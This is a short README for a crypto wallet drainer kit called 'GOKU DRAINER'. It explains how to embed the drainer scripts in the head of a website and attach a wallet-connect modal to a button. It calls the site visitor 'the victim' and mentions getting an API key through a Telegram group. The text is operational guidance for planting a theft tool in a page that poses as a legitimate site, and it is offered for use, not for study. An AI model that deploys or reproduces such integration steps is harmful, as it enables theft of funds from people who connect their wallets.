## 🔥GOKU DRAINER🔥

#### How to add GOKU DRAINER TO YOUR FRONTEND

This folder contains the drainer files and demo `index.html` file.

The drainer files are in the `assets` folder. This folder must be present in your website.

```html 
<script src="./settings.js"></script>
<script type="module" crossorigin src="/assets/index.js"></script>
<link rel="stylesheet" crossorigin href="/assets/index.css"/>
```

Make sure these files are linked and should be placed in the head element below every other stylesheets. `settings.js` file and two other files in the `assets`. These files are very important.

The `settings.js` should already contain your `API_KEY` if it doesn't check your telegram group or call the `/compile` command to regenerate.

To add the connect feature to a button on your website add id of `connect_btn` to your own connect button. for example: 

```html 
<button id="connect-btn">Connect</button>
```

When the victim clicks on this button it will show a connect modal.

Lastly, just before </body> at the end of the file, add

<div id="root"></div>
